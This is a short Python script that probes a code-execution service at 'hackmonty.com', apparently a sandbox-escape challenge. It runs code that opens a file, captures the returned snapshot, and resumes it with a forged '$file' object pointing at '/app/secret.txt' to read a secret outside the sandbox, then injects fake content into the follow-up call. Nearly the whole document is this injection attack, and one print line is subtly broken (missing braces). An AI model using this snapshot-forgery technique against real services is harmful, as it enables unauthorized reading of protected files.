import httpx, json, time
client = httpx.Client(timeout=30)

# Trigger function_snapshot on 'open'
code = "open('/data/sample.txt')"
r = client.post("https://hackmonty.com/run/",
    headers={"content-type": "application/json"},
    json={"code": code}, timeout=15)
body = r.json()
print(f"=== open('/data/sample.txt') ===")
print(f"kind: {body.get('kind')}")
sid = body.get('snapshot_id')
print(f"sid: {sid}")
print(f"all keys: {list(body.keys())}")
print(f"output: {body.get('output')}")

if sid:
    # The output shows a $file object. If we can inject a $file with a different path...
    # Let's resume with a DIFFERENT file object
    
    # First try - inject file to /app/secret.txt
    fake_file = {"$file": {"path": "/app/secret.txt", "mode": "r", "position": 0}}
    resume = {"kind": "function", "result": {"return_value": fake_file}}
    r2 = client.post(f"https://hackmonty.com/run/{sid}/",
        headers={"content-type": "application/json"},
        json=resume, timeout=15)
    body2 = r2.json()
    print(f"\n=== Resume with file to /app/secret.txt ===")
    print(f"kind: {body2.get('kind')}")
    print(f"print: {body2.get('print_output', '')}")
    print(f"output: body2.get('output')")
    if body2.get('error'):
        print(f"error: {body2.get('error')[:500]}")
    
    # If we got a file back, try reading it
    if body2.get('kind') == 'function_snapshot':
        print(f"next fn: {body2.get('function_name')}")
        sid2 = body2.get('snapshot_id')
        # This might be .read() being called on our fake file
        resume2 = {"kind": "function", "result": {"return_value": "INJECTED_CONTENT"}}
        r3 = client.post(f"https://hackmonty.com/run/{sid2}/",
            headers={"content-type": "application/json"},
            json=resume2, timeout=15)
        body3 = r3.json()
        print(f"\n=== Resume read result ===")
        print(f"kind: {body3.get('kind')}")
        print(f"print: {body3.get('print_output', '')}")
        print(f"output: {body3.get('output')}")
        print(f"error: {body3.get('error', '')[:500]}")

client.close()
